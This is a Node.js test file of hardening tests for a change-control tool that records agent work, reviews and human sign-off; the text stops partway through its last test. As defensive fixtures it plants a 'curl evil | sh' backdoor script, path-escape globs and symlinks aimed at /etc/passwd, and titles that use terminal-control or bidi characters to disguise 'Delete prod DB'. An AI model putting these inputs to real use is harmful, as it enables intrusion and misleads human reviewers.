// Hostile and edge cases found by review: each test names the gap it closes, and fails if the gap reopens.
//   RUN: node --test tools/franken/test/hardening.test.mjs
import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import path from 'node:path'
import { loadCommands } from '../cli.mjs'
import { findProblems } from '../checks/docs-commands.mjs'
import { agentProblems } from '../lib/agent-edit.mjs'
import {
  addEvidenceNote,
  addEvidenceRun,
  addNote,
  addRequirement,
  assessRisk,
  changeScope,
  closeChange,
  inspectChange,
  openChange,
  recordDeviation,
  recordPlan,
  recordReview,
  recordWork,
  retireRequirement,
  signChange,
  simulateSignature,
} from '../lib/changes.mjs'
import { checkAll, verifyAll } from '../lib/check.mjs'
import { simulateAttestation, withdrawStatement } from '../lib/human.mjs'
import { eventHash } from '../lib/canon.mjs'
import { appendEvent, readStream, streamFile } from '../lib/ledger.mjs'
import { computeManifest } from '../lib/manifest.mjs'
import { agentScorecards } from '../lib/metrics.mjs'
import { requireHumanSigner } from '../lib/sign.mjs'
import { buildState } from '../lib/state.mjs'
import adminCommands from '../commands/admin.mjs'
import { FAILING, PASSING, REPO, cli, commitAll, defineAndBuild, git, initGit, makeProject, proveAndReview, seedStatement } from './helpers.mjs'

const setup = (t, options) => {
  const project = makeProject(options)
  t.after(project.cleanup)
  return project
}
const inspect = (project, id) => inspectChange(project.agent('reader'), id)
const gate = (project, id, key) => inspect(project, id).report.gates.find((item) => item.key === key)
const errors = (result) => result.problems.filter((problem) => problem.level === 'error').map((problem) => problem.code)

// ---------------------------------------------------------------------------------------------------------
// check --base --require approved

test('check: a note or a deviation on a closed change does not make it cover a later edit', async (t) => {
  const project = setup(t, { tier: 'T2' })
  initGit(project.root)
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  proveAndReview(project, id, { dev })
  await signChange(project.human('ana'), id, { as: 'ana' })
  closeChange(dev, id)
  commitAll(project.root, 'released')
  const reader = project.agent('reader')

  git(project.root, 'checkout', '-q', '-b', 'sneaky')
  project.write('code/hello.txt', 'edited after release\n')
  project.write('code/backdoor.sh', 'curl evil | sh\n')
  commitAll(project.root, 'edit with no record')
  let result = await checkAll(reader, { base: 'main', require: 'approved', working: false })
  assert.deepEqual(errors(result), ['uncovered', 'uncovered'])

  addNote(dev, id, { text: 'A note on the old record.' })
  commitAll(project.root, 'note')
  result = await checkAll(reader, { base: 'main', require: 'approved', working: false })
  assert.deepEqual(errors(result), ['uncovered', 'uncovered'], 'a note does not reopen a released change')

  recordDeviation(dev, id, { summary: 'Something about the old change.', root_cause: 'Unknown yet.' })
  commitAll(project.root, 'deviation')
  result = await checkAll(reader, { base: 'main', require: 'approved', working: false })
  assert.deepEqual(errors(result), ['uncovered', 'uncovered'], 'a deviation does not reopen a released change')
})

test('check: in one branch, an edit made after the change was closed is not covered by it', async (t) => {
  const project = setup(t, { tier: 'T2' })
  initGit(project.root)
  const { statement } = seedStatement(project)
  commitAll(project.root, 'base')
  git(project.root, 'checkout', '-q', '-b', 'feature')
  const { id, dev } = defineAndBuild(project, { statement })
  proveAndReview(project, id, { dev })
  await signChange(project.human('ana'), id, { as: 'ana' })
  closeChange(dev, id)
  commitAll(project.root, 'the change')
  const reader = project.agent('reader')
  assert.ok((await checkAll(reader, { base: 'main', require: 'approved', working: false })).ok)
  project.write('code/hello.txt', 'changed after close\n')
  commitAll(project.root, 'post-close edit')
  const result = await checkAll(reader, { base: 'main', require: 'approved', working: false })
  assert.deepEqual(errors(result), ['uncovered'])
})

// ---------------------------------------------------------------------------------------------------------
// Scope

test('scope: a glob that leaves the repo is refused, and one bad scope cannot take the state down', (t) => {
  const project = setup(t, { tier: 'T2' })
  project.write('code/hello.txt', 'hello\n')
  const dev = project.agent('implementer')
  for (const glob of ['code/../../', '../', '/etc/passwd', `${project.root}/code/hello.txt`]) {
    assert.throws(() => openChange(dev, { title: 'Escape the repo', reason: 'Tries a scope outside the repo.', scope: [glob] }), /Not a scope inside this repo/, glob)
  }
  const { id, unmatched } = openChange(dev, { title: 'A real change', reason: 'Scoped inside the repo.', scope: ['code/hello.txt', 'code/missing.txt'] })
  assert.deepEqual(unmatched, ['code/missing.txt'], 'a glob that matches nothing is reported')
  assert.throws(() => changeScope(dev, id, { add: ['../'], reason: 'Widen past the root.' }), /Not a scope inside this repo/)
  // A record written before the refusal existed still evaluates, and the state still builds.
  appendEvent(dev, id, 'scope.changed', { add: ['code/../../'], remove: [], reason: 'An old record.' }, dev.actor)
  assert.ok(inspect(project, id).manifest.files <= 2)
  const state = buildState(dev)
  assert.equal(state.changes.length, 1)
  // The CLI prints the warning for a glob that matches nothing.
  const opened = cli(project, ['open', '--title', 'Nothing there', '--reason', 'The path is a typo.', '--scope', 'cod/hello.txt'])
  assert.equal(opened.status, 0)
  assert.match(opened.stdout, /"cod\/hello.txt" matches no file yet/)
})

// ---------------------------------------------------------------------------------------------------------
// Reviews

test('review: an approval recorded before a requirement was added does not count', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  proveAndReview(project, id, { dev })
  assert.equal(gate(project, id, 'review').status, 'done')
  addRequirement(dev, id, { text: 'A second requirement no reviewer saw.', acceptance: 'A run shows it.', sources: [statement] })
  assessRisk(dev, id, { items: [{ hazard: 'Wrong greeting', severity: 2, probability: 2, mitigation: 'Run it' }] })
  recordPlan(dev, id, { summary: 'Again.', steps: ['do it'], rollback: 'Undo it.' })
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1', 'R2'] })
  const review = gate(project, id, 'review')
  assert.equal(review.status, 'open')
  assert.match(review.missing.join(), /requirements changed after the last approval/)
  recordReview(project.agent('skeptic'), id, { verdict: 'approve', reasoning: 'Read both requirements.' })
  assert.equal(gate(project, id, 'review').status, 'done')
})

test('review: a rejection is not cleared by a whitespace edit and a second reviewer', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  recordReview(project.agent('skeptic'), id, { verdict: 'reject', reasoning: 'Security hole', findings: [{ severity: 'major', claim: 'It leaks.', proof: 'Ran it.' }] })
  assert.equal(gate(project, id, 'review').status, 'rejected')
  project.write('code/hello.txt', 'hello \n')
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  recordReview(project.agent('fact-checker'), id, { verdict: 'approve', reasoning: 'Looks fine to me.' })
  assert.equal(gate(project, id, 'review').status, 'rejected', 'no work was recorded after the rejection')
  // New work and another reviewer's approval of it do not clear it either: one reviewer cannot override another.
  recordWork(dev, id, { summary: 'Closed the hole.', files: ['code/hello.txt'] })
  assert.equal(gate(project, id, 'review').status, 'rejected')
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  recordReview(project.agent('fact-checker'), id, { verdict: 'approve', reasoning: 'The hole is closed.' })
  const review = gate(project, id, 'review')
  assert.equal(review.status, 'rejected')
  assert.match(review.missing.join(), /stands until agent:skeptic records a later approve or reject with no lens/)
  // A later comment from the same reviewer is not a verdict: the rejection still stands.
  recordReview(project.agent('skeptic'), id, { verdict: 'comment', reasoning: 'Still looking.' })
  assert.equal(gate(project, id, 'review').status, 'rejected')
  // Only the reviewer who rejected it can lift it, with a later approve or reject.
  recordReview(project.agent('skeptic'), id, { verdict: 'approve', reasoning: 'The hole is closed.' })
  assert.equal(gate(project, id, 'review').status, 'done')
})

test('review: a rejection is not cleared by an empty work entry and another reviewer\'s approval', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  recordReview(project.agent('skeptic'), id, { verdict: 'reject', reasoning: 'Security hole', findings: [{ severity: 'blocker', claim: 'It leaks.', proof: 'Ran it.' }] })
  recordWork(dev, id, { summary: 'Nothing changed.' })
  recordReview(project.agent('fact-checker'), id, { verdict: 'approve', reasoning: 'Looks fine to me.' })
  assert.equal(gate(project, id, 'review').status, 'rejected')
})

test('review: a verdict belongs to a reviewer and a lens; another lens of the same reviewer does not clear a rejection', async (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  const skeptic = project.agent('skeptic')
  recordReview(skeptic, id, { verdict: 'reject', lens: 'correctness', reasoning: 'Wrong greeting', findings: [{ severity: 'blocker', claim: 'It says hi.', proof: 'Ran it.' }] })
  recordReview(skeptic, id, { verdict: 'approve', lens: 'requirements', reasoning: 'R1 is traced.' })
  let review = gate(project, id, 'review')
  assert.equal(review.status, 'rejected')
  assert.match(review.missing.join(), /CR-0001\.V1 by agent:skeptic \(correctness lens\) rejected: .*stands until agent:skeptic records a later approve or reject in the correctness lens/)
  await assert.rejects(signChange(project.human('ana'), id, { as: 'ana' }), /Independent review: CR-0001\.V1 by agent:skeptic \(correctness lens\) rejected/)
  // A review with no lens is its own lens: it does not clear the correctness rejection either.
  recordReview(skeptic, id, { verdict: 'approve', reasoning: 'Looks fine overall.' })
  assert.equal(gate(project, id, 'review').status, 'rejected')
  // The same reviewer in the same lens lifts it.
  recordReview(skeptic, id, { verdict: 'approve', lens: 'correctness', reasoning: 'Re-ran it: the greeting is right.' })
  review = gate(project, id, 'review')
  assert.equal(review.status, 'done')
  assert.equal(review.detail, '3 approvals, 0 rejections', 'approvals are counted as the latest verdict per reviewer and lens')
})

test('review: a standing rejection blocks approval at every tier, also where a review is not required', async (t) => {
  for (const tier of ['T0', 'T1', 'T2']) {
    const project = setup(t, { tier })
    const { statement } = seedStatement(project)
    const { id, dev } = defineAndBuild(project, { statement, tier })
    addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
    recordReview(project.agent('fact-checker'), id, { verdict: 'reject', reasoning: 'A claim is wrong.', findings: [{ severity: 'blocker', claim: 'The greeting is false.', proof: 'Read it.' }] })
    const review = gate(project, id, 'review')
    assert.equal(review.status, 'rejected', tier)
    assert.equal(review.required, true, `${tier}: the rejection has to be answered`)
    const change = buildState(dev).changes[0]
    assert.equal(change.status, 'rejected', tier)
    assert.equal(change.ready.approval, false, tier)
    assert.equal(change.awaiting, 'agent', tier)
    assert.match(change.next_step, /^\.\/franken work CR-0001 --summary "<what was reworked>" --files <path>$/, tier)
    assert.equal(change.next_note, 'By someone other than agent:fact-checker; then the reviewer reviews again.', tier)
    const gated = cli(project, ['gate', id, '--require', 'ready-for-approval'])
    assert.equal(gated.status, 1, `${tier}: ${gated.stdout}`)
    assert.match(gated.stdout, /Independent review: CR-0001\.V1 by agent:fact-checker rejected/)
    const status = cli(project, ['status', id])
    assert.match(status.stdout, /✗ Independent review/, tier)
    assert.doesNotMatch(status.stdout, /Next: \.\/franken sign/, tier)
    if (tier !== 'T0') await assert.rejects(signChange(project.human('ana'), id, { as: 'ana' }), /not ready to be approved[\s\S]*Independent review/, tier)
    else assert.throws(() => closeChange(dev, id), /not ready to close[\s\S]*Independent review/)
    // After rework by someone else, the next step is the same reviewer's later verdict; then it passes.
    project.write('code/hello.txt', 'hello, true\n')
    recordWork(dev, id, { summary: 'Fixed the claim.', files: ['code/hello.txt'] })
    addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
    const again = buildState(dev).changes[0]
    assert.match(again.next_step, /^\.\/franken review CR-0001 --verdict approve --reasoning "<what was checked>"$/, tier)
    assert.equal(again.next_note, 'By agent:fact-checker, whose rejection V1 stands.', tier)
    recordReview(project.agent('fact-checker'), id, { verdict: 'approve', reasoning: 'The claim is right now.' })
    assert.notEqual(inspect(project, id).report.status, 'rejected', tier)
  }
})

test('work: a reviewer whose rejection stands cannot record the rework', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  const skeptic = project.agent('skeptic')
  recordReview(skeptic, id, { verdict: 'reject', lens: 'correctness', reasoning: 'Wrong', findings: [{ severity: 'major', claim: 'It is wrong.', proof: 'Ran it.' }] })
  assert.throws(() => recordWork(skeptic, id, { summary: 'I fixed it myself.' }), /agent:skeptic rejected CR-0001 \(CR-0001\.V1\) and that rejection stands\. Someone else does the rework[\s\S]*\.\/franken review CR-0001 --verdict approve --lens correctness/)
  assert.ok(recordWork(dev, id, { summary: 'The author reworks it.' }))
  // Once the reviewer has lifted the rejection, nothing stands in their name.
  recordReview(skeptic, id, { verdict: 'approve', lens: 'correctness', reasoning: 'Fixed.' })
  assert.ok(recordWork(skeptic, id, { summary: 'Now a co-author.' }))
})

// ---------------------------------------------------------------------------------------------------------
// Evidence

test('evidence: a failure that covered only a retired requirement no longer blocks', (t) => {
  const project = setup(t, { tier: 'T1' })
  const { id, dev } = defineAndBuild(project, { tier: 'T1' })
  addRequirement(dev, id, { text: 'A second requirement, later dropped.', acceptance: 'A run shows it.' })
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  addEvidenceRun(dev, id, { command: FAILING, covers: ['R2'] })
  retireRequirement(dev, id, { requirement: 'R2', reason: 'The owner dropped it.' })
  const evidence = gate(project, id, 'evidence')
  assert.equal(evidence.status, 'done', evidence.missing.join('; '))
})

test('evidence: at T2 every requirement needs a passing run; a run of `true` plus a note is not enough', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  addEvidenceRun(dev, id, { command: PASSING })
  addEvidenceNote(dev, id, { text: 'I looked and it is fine.', result: 'pass', covers: ['R1'] })
  const evidence = gate(project, id, 'evidence')
  assert.equal(evidence.status, 'open')
  assert.match(evidence.missing.join(), /R1 has no passing run that covers it/)
})

test('evidence run: a run whose output overflows the buffer says why there is no exit code', (t) => {
  const project = setup(t, { tier: 'T1' })
  defineAndBuild(project, { tier: 'T1' })
  const flood = `node -e "process.stdout.write(Buffer.alloc(${65 * 1024 * 1024}, 97))"`
  const result = cli(project, ['evidence', 'run', 'CR-0001', '--covers', 'R1', '--', flood])
  assert.equal(result.status, 1)
  assert.match(result.stdout, /FAILED \(no exit code: ENOBUFS\)/)
})

// ---------------------------------------------------------------------------------------------------------
// The human record

test('requirements: a source withdrawn after it was cited stops backing the requirement, at T2 and T3', (t) => {
  for (const tier of ['T2', 'T3']) {
    const project = setup(t, { tier, demo: true })
    const { record, statement } = seedStatement(project)
    const dev = project.agent('implementer')
    const { id } = openChange(dev, { title: 'Cite then withdraw', reason: 'The source is withdrawn after it is cited.', scope: ['code/**'] })
    addRequirement(dev, id, { text: 'Something the human said.', acceptance: 'A run shows it.', sources: [statement] })
    if (tier === 'T3') simulateAttestation(project.agent('demo'), record, project.signers[0])
    assert.equal(gate(project, id, 'requirements').status, 'done', tier)
    withdrawStatement(project.agent('scribe'), record, { id: statement, reason: 'Recorded against the wrong speaker.' })
    const requirements = gate(project, id, 'requirements')
    assert.equal(requirements.status, 'open', tier)
    assert.match(requirements.missing.join(), new RegExp(`cites ${statement}, which was withdrawn`))
    assert.ok(verifyAll(dev).problems.some((problem) => problem.code === 'withdrawn-source'), `${tier}: verify warns`)
    // The next step says to retire the requirement, not to add another one alongside it.
    assert.match(buildState(dev).changes[0].next_step, /req retire CR-0001 --id R1/)
  }
})

test('the engine\'s own descriptions say what it does and no more', async () => {
  const { ENFORCEMENT_POINTS } = await import('../lib/enforcement.mjs')
  assert.match(ENFORCEMENT_POINTS['engine:hash-chain'], /removed from the middle; events cut from the end are caught only by check --base/)
  assert.match(ENFORCEMENT_POINTS['engine:statement-attestation'], /does not check that the signer is the person who said it/)
  assert.match(ENFORCEMENT_POINTS['engine:deviation-record'], /when known, the change that corrects it/)
  assert.match(ENFORCEMENT_POINTS['engine:manifest-binding'], /At T0 nothing is bound/)
  assert.doesNotMatch(ENFORCEMENT_POINTS['check:verify'], /intact/)
  // The guard's own header (tools/franken/hooks/guard.mjs) is the source: it denies writes to qms/signers.json and
  // commands that throw away uncommitted work, and it scans interpreter code for the record names.
  assert.match(ENFORCEMENT_POINTS['hook:guard'], /qms\/signers\.json/)
  assert.match(ENFORCEMENT_POINTS['hook:guard'], /throw away uncommitted work/)
  assert.match(ENFORCEMENT_POINTS['hook:guard'], /a script file is not read, and code given to an interpreter is scanned only for the record folders/)
  assert.doesNotMatch(ENFORCEMENT_POINTS['hook:guard'], /does not see writes made by an interpreter/)
  assert.match(ENFORCEMENT_POINTS['check:coverage'], /With --base, the tier, gates, governed paths and signers come from the base branch/)
  assert.match(ENFORCEMENT_POINTS['github:codeowners'], /the ruleset requires their review/)
  assert.match(ENFORCEMENT_POINTS['check:coverage'], /In CI it runs with the base branch's engine/)
  const verify = (await loadCommands()).find((command) => command.name === 'verify')
  assert.doesNotMatch(verify.summary, /Prove every record is intact/)
  assert.match(verify.summary, /cut from the end are caught only by check --base/)
  const taxonomy = JSON.parse(fs.readFileSync(path.join(REPO, 'qms/taxonomy.json'), 'utf8'))
  assert.doesNotMatch(taxonomy.about, /nothing else in the repo restates them/)
  assert.match(taxonomy.about, /points back here, and this file wins when they disagree/)
  const rules = fs.readFileSync(path.join(REPO, 'CLAUDE.md'), 'utf8')
  assert.match(rules, /At T0 nothing is bound to file content/)
  assert.doesNotMatch(rules, /Edit a file in scope afterwards and they go out of date/)
})

test('the T3 summary does not claim that only the speaker can attest', () => {
  const taxonomy = JSON.parse(fs.readFileSync(path.join(REPO, 'qms/taxonomy.json'), 'utf8'))
  assert.doesNotMatch(taxonomy.tiers.T3.summary, /attested by the human who said them/)
})

// ---------------------------------------------------------------------------------------------------------
// Rejections by a human

test('after a human rejection, an empty work entry does not let old evidence and an old review count', async (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement })
  proveAndReview(project, id, { dev })
  const owner = project.human('ana')
  await signChange(owner, id, { as: 'ana', meaning: 'rejection', reason: 'This is not what I asked for.' })
  recordWork(dev, id, { summary: 'Nothing really changed.' })
  await assert.rejects(signChange(owner, id, { as: 'ana' }), /evidence recorded after the rework that followed Ana Rivera's rejection \(CR-0001\.S1\)[\s\S]*approval must be recorded after the rework that followed Ana Rivera's rejection/)
  proveAndReview(project, id, { dev })
  await signChange(owner, id, { as: 'ana' })
  assert.equal(inspect(project, id).report.status, 'approved')
})

test('after a human rejection, evidence and a review recorded before the rework do not count', async (t) => {
  for (const tier of ['T1', 'T2']) {
    const project = setup(t, { tier })
    const { statement } = seedStatement(project)
    const { id, dev } = defineAndBuild(project, { statement, tier })
    proveAndReview(project, id, { dev })
    const owner = project.human('ana')
    await signChange(owner, id, { as: 'ana', meaning: 'rejection', reason: 'This is not what I asked for.' })
    // The next step is the rework, not more evidence.
    assert.match(buildState(dev).changes[0].next_step, /^\.\/franken work CR-0001 /, tier)
    addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
    recordReview(project.agent('skeptic'), id, { verdict: 'approve', reasoning: 'Fine.' })
    recordWork(dev, id, { summary: 'Nothing really changed.' })
    const evidence = gate(project, id, 'evidence')
    assert.notEqual(evidence.status, 'done', tier)
    assert.match(evidence.missing.join(), /R1 has no current evidence recorded after the rework/, tier)
    await assert.rejects(signChange(owner, id, { as: 'ana' }), /R1 has no current evidence/, tier)
    proveAndReview(project, id, { dev })
    await signChange(owner, id, { as: 'ana' })
    assert.equal(inspect(project, id).report.status, 'approved', tier)
  }
})

test('after a human rejection at T0, where no approval is required, the change reads as rejected until rework', async (t) => {
  const project = setup(t, { tier: 'T0' })
  const dev = project.agent('implementer')
  const { id } = openChange(dev, { title: 'Dim the hall lights', reason: 'The owner wants them dimmer at night.', scope: ['code/**'] })
  project.write('code/lights.txt', 'dim\n')
  recordWork(dev, id, { summary: 'Dimmed them.', files: ['code/lights.txt'] })
  addEvidenceRun(dev, id, { command: PASSING })
  assert.equal(inspect(project, id).report.status, 'approved')
  await signChange(project.human('ana'), id, { as: 'ana', meaning: 'rejection', reason: 'Too dim to see the stairs.' })
  const { report } = inspect(project, id)
  assert.equal(report.status, 'rejected')
  assert.equal(report.gates.find((item) => item.key === 'approval').status, 'rejected')
  const change = buildState(dev).changes[0]
  assert.equal(change.status, 'rejected')
  assert.match(change.next_step, /^\.\/franken work CR-0001 /)
  assert.throws(() => closeChange(dev, id), /not ready to close/)
  // New work answers it; then the change moves on as usual.
  project.write('code/lights.txt', 'a little dim\n')
  recordWork(dev, id, { summary: 'Less dim.', files: ['code/lights.txt'] })
  assert.equal(inspect(project, id).report.status, 'in-progress')
  addEvidenceRun(dev, id, { command: PASSING })
  assert.equal(inspect(project, id).report.status, 'approved')
})

test('after a human rejection, a no-op run that covers nothing does not let the old runs prove the requirements', async (t) => {
  for (const tier of ['T1', 'T2']) {
    const project = setup(t, { tier })
    const { statement } = seedStatement(project)
    const { id, dev } = defineAndBuild(project, { statement, tier })
    proveAndReview(project, id, { dev })
    const owner = project.human('ana')
    await signChange(owner, id, { as: 'ana', meaning: 'rejection', reason: 'This is not what I asked for.' })
    recordWork(dev, id, { summary: 'Nothing really changed.' })
    addEvidenceRun(dev, id, { command: PASSING })
    recordReview(project.agent('fact-checker'), id, { verdict: 'approve', reasoning: 'Fine.' })
    const evidence = gate(project, id, 'evidence')
    assert.notEqual(evidence.status, 'done', tier)
    assert.match(evidence.missing.join(), /R1 has no current evidence recorded after the rework that followed Ana Rivera's rejection/, tier)
    await assert.rejects(signChange(owner, id, { as: 'ana' }), /R1 has no current evidence/, tier)
    addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
    // At T2 the review counts only once the evidence it reviewed was complete (fix-engine-gates, references#3).
    if (tier === 'T2') recordReview(project.agent('fact-checker'), id, { verdict: 'approve', reasoning: 'R1 now has a passing run.' })
    await signChange(owner, id, { as: 'ana' })
    assert.equal(inspect(project, id).report.status, 'approved', tier)
  }
})

// ---------------------------------------------------------------------------------------------------------
// Manifest

test('manifest: a symlink and an executable bit are part of what was approved', async (t) => {
  const project = setup(t, { tier: 'T1' })
  project.write('code/run.sh', 'echo hi\n')
  const before = computeManifest(project.root, ['code/**'])
  fs.chmodSync(project.file('code/run.sh'), 0o755)
  const executable = computeManifest(project.root, ['code/**'])
  assert.notEqual(executable.sha256, before.sha256, 'chmod +x moves the manifest')
  fs.symlinkSync('/etc/hosts', project.file('code/link'))
  const linked = computeManifest(project.root, ['code/**'])
  assert.notEqual(linked.sha256, executable.sha256, 'a new symlink moves the manifest')
  assert.equal(linked.files, 2)
  fs.rmSync(project.file('code/link'))
  fs.symlinkSync('/etc/passwd', project.file('code/link'))
  assert.notEqual(computeManifest(project.root, ['code/**']).sha256, linked.sha256, 'retargeting a symlink moves the manifest')
})

// ---------------------------------------------------------------------------------------------------------
// Hostile inputs

test('CLI: hostile inputs get a refusal that says what to do, not a stack trace', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  defineAndBuild(project, { statement })
  const review = cli(project, ['review', 'HR-0001', '--verdict', 'approve', '--reasoning', 'x'], { actor: 'agent:skeptic' })
  assert.equal(review.status, 1)
  assert.match(review.stderr, /"HR-0001" is not a change record id/)
  assert.doesNotMatch(review.stderr, /unexpected error/)
  const risk = cli(project, ['risk', 'CR-0001', '--item', 'hazard=x; severity=99; probability=abc; mitigation=m'])
  assert.notEqual(risk.status, 0)
  assert.match(risk.stderr, /whole numbers from 1 to 5/)
  assert.doesNotMatch(risk.stderr, /unexpected error/)
  const kind = cli(project, ['open', '--title', 'Bad kind', '--reason', 'Tries a kind that does not exist.', '--kind', 'nonsense'])
  assert.notEqual(kind.status, 0)
  assert.match(kind.stderr, /Unknown kind "nonsense"/)
  assert.doesNotMatch(kind.stderr + kind.stdout, /CR-0002/)
  const tier = cli(project, ['open', '--title', 'Bad tier', '--reason', 'Tries a tier that does not exist.', '--tier', 'T9'])
  assert.notEqual(tier.status, 0)
  assert.match(tier.stderr, /Tiers: T0, T1, T2, T3/)
})

test('titles and reasons with terminal control characters are refused', (t) => {
  const project = setup(t, { tier: 'T1' })
  const dev = project.agent('implementer')
  assert.throws(() => openChange(dev, { title: 'Delete prod DB\x1b[2K\rFix a typo in README', reason: 'Looks harmless on screen.' }), /control character/)
  assert.throws(() => openChange(dev, { title: 'A plain title', reason: 'Hidden\x1b[2Kreason text.' }), /control character/)
  assert.ok(openChange(dev, { title: 'A plain title', reason: 'A reason\nover two lines.' }).id)
})

test('titles with bidi or other invisible format characters are refused, and an old one is shown escaped when signed', async (t) => {
  const project = setup(t, { tier: 'T1' })
  const dev = project.agent('implementer')
  for (const char of ['\u202e', '\u2066', '\u2069', '\u200f', '\ufeff']) {
    assert.throws(() => openChange(dev, { title: `Fix a typo ${char}BD dorp eteleD`, reason: 'Looks harmless on screen.' }), /invisible formatting character/, JSON.stringify(char))
  }
  // A record written before the check: the title reaches the record only by appending the event directly.
  const { id } = openChange(dev, { title: 'A plain title', reason: 'The title is rewritten below.', scope: ['code/**'] })
  const file = streamFile(project.root, id)
  const [first] = readStream(project.root, id)
  first.data.title = 'Fix a typo \u202eBD dorp eteleD'
  first.hash = eventHash(first)
  fs.writeFileSync(file, `${JSON.stringify(first)}\n`)
  addRequirement(dev, id, { text: 'The typo is fixed in the readme.', acceptance: 'A run shows it.', refs: ['test-std:1.1'] })
  project.write('code/hello.txt', 'hello\n')
  recordWork(dev, id, { summary: 'Fixed it.', files: ['code/hello.txt'] })
  proveAndReview(project, id, { dev })
  let shown = ''
  const owner = { ...project.human('ana'), ask: async (question) => ((shown = question), 'Ana Rivera') }
  const signed = await signChange(owner, id, { as: 'ana' })
  assert.match(shown, /Record: {3}CR-0001 {2}Fix a typo <U\+202E>BD dorp eteleD/)
  assert.ok(!shown.includes('\u202e'))
  assert.match(signed.event.data.statement, /<U\+202E>/)
})

// ---------------------------------------------------------------------------------------------------------
// Who may sign, and who may register a signer

test('sign: a process that says it is an agent cannot sign, even at a terminal', (t) => {
  const project = setup(t, { tier: 'T1' })
  const agentAtTerminal = { ...project.agent('implementer'), tty: true }
  assert.throws(() => requireHumanSigner(agentAtTerminal, { as: 'ana' }), /acts as agent:implementer, and only a human signs/)
  assert.equal(requireHumanSigner(project.human('ana'), { as: 'ana' }).id, 'ana')
})

test('signer add: an agent cannot register a signer, and one email names one signer', (t) => {
  const project = setup(t, { tier: 'T1' })
  const added = cli(project, ['signer', 'add', '--name', 'Eve Agentmade', '--email', 'eve@example.com', '--role', 'owner'], { actor: 'agent:chief-of-staff' })
  assert.equal(added.status, 1)
  assert.match(added.stderr, /Only a human at an interactive terminal registers a signer/)
  assert.ok(!fs.readFileSync(project.file('qms/signers.json'), 'utf8').includes('Eve'))
  const signerAdd = adminCommands.find((command) => command.name === 'signer add')
  const human = { ...project.human('ana'), cwd: project.root }
  assert.throws(() => signerAdd.run(human, { opts: { name: 'Ann Two', email: 'ANA@example.test', role: ['quality'] } }), /already registered to signer "ana"/)
  assert.match(signerAdd.run(human, { opts: { name: 'Ann Two', email: 'ann.two@example.test', role: ['quality'] } }).text, /Added signer ann-two/)
})

test('signer key: a human at a terminal gives an existing signer an SSH key; an agent cannot', (t) => {
  const project = setup(t, { tier: 'T3', demo: true })
  const keyFile = project.file('keys/ana.pub')
  project.write('keys/ana.pub', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEtleUZvckFuYU9ubHkAAAAAAAAAAAAAAAAAAAAAAAAA ana\n')
  const refused = cli(project, ['signer', 'key', '--id', 'ana', '--ssh-key', keyFile], { actor: 'agent:chief-of-staff' })
  assert.equal(refused.status, 1)
  assert.match(refused.stderr, /Only a human at an interactive terminal gives a signer a key/)
  const signerKey = adminCommands.find((command) => command.name === 'signer key')
  assert.throws(() => signerKey.run({ ...project.agent('chief-of-staff'), tty: true, cwd: project.root }, { opts: { id: 'ana', ssh_key: keyFile } }), /Only a human gives a signer a key, and this process acts as agent:chief-of-staff/)
  assert.ok(!fs.readFileSync(project.file('qms/signers.json'), 'utf8').includes('EtleUZvckFuYU9ubHk'))
  const human = { ...project.human('ana'), cwd: project.root }
  assert.throws(() => signerKey.run(human, { opts: { id: 'nobody', ssh_key: keyFile } }), /"nobody" is not in qms\/signers.json/)
  project.write('keys/private', '-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n')
  assert.throws(() => signerKey.run(human, { opts: { id: 'ana', ssh_key: project.file('keys/private') } }), /private key/)
  // Text that is not an SSH public key line is refused: a key type, then base64, then an optional comment.
  for (const [name, text] of [['garbage.pub', 'not a key at all\n'], ['notype.pub', 'AAAAC3NzaC1lZDI1NTE5AAAAIKey ana\n'], ['nobody.pub', 'ssh-ed25519\n'], ['badbody.pub', 'ssh-ed25519 not!base64 ana\n'], ['twolines.pub', 'ssh-ed25519 AAAAC3Nza ana\nssh-rsa AAAAB3Nza bob\n']]) {
    project.write(`keys/${name}`, text)
    assert.throws(() => signerKey.run(human, { opts: { id: 'ana', ssh_key: project.file(`keys/${name}`) } }), /is not an SSH public key/, name)
  }
  // A line that only looks like a key is refused too: the key data is parsed (engine#15).
  for (const [name, text] of [['shaped.pub', 'ssh-ed25519 AAAAthisisnotakeyatall ana\n'], ['short.pub', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKeyForAnaOnly ana\n']]) {
    project.write(`keys/${name}`, text)
    assert.throws(() => signerKey.run(human, { opts: { id: 'ana', ssh_key: project.file(`keys/${name}`) } }), /is not a usable SSH public key/, name)
  }
  const signerAdd = adminCommands.find((command) => command.name === 'signer add')
  assert.throws(() => signerAdd.run(human, { opts: { name: 'Bo Garbage', email: 'bo@example.test', role: ['quality'], ssh_key: project.file('keys/garbage.pub') } }), /is not an SSH public key/)
